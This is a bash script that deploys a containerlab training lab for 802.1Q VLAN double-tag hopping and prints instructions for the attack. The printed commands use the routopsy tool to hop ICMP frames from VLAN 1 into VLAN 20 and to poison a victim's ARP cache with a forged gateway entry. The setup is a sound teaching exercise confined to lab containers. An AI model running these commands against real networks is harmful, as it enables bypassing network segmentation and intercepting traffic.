#!/usr/bin/env bash
# Deploy the 802.1Q VLAN double-tag hopping lab. Switches + attacker use the
# routopsy image (build it first:
#   docker build -t routopsy -f ../../../routopsy-toolkit/Dockerfile ../../../routopsy-toolkit
# ).
set -euo pipefail
cd "$(dirname "$0")"

sudo containerlab deploy -t vlan.clab.yml

cat <<'EOF'

Lab up. attacker is on VLAN 1 (10.0.1.66); victim is on VLAN 20 (10.0.20.10),
across the trunk. The attacker cannot reach VLAN 20 normally — double-tag to it:

  # Watch the victim for frames that hopped in (separate shell):
  sudo docker exec clab-routopsyvlan-victim tcpdump -ni eth1 -e icmp or arp

  # ICMP echo hopped from VLAN 1 into VLAN 20:
  sudo docker exec clab-routopsyvlan-attacker \
    routopsy --vlan-hop --interface eth1 --vlan-native 1 --vlan-target 20 \
             --vlan-target-ip 10.0.20.10 --vlan-src-ip 10.0.20.66 --vlan-count 5

  # Or poison a VLAN-20 host's ARP cache from VLAN 1 (gratuitous ARP for the gw):
  ATK=$(sudo docker exec clab-routopsyvlan-attacker cat /sys/class/net/eth1/address)
  sudo docker exec clab-routopsyvlan-attacker \
    routopsy --vlan-hop --interface eth1 --vlan-native 1 --vlan-target 20 \
             --vlan-src-ip 10.0.20.1 --vlan-arp-mac "$ATK" --vlan-count 5
  sudo docker exec clab-routopsyvlan-victim ip neigh show 10.0.20.1   # -> attacker MAC

The victim sees the frames even though it is in a different VLAN. It is one-way:
the victim has no tagged path to reply to the attacker in VLAN 1.

Tear down with ./destroy.sh
EOF
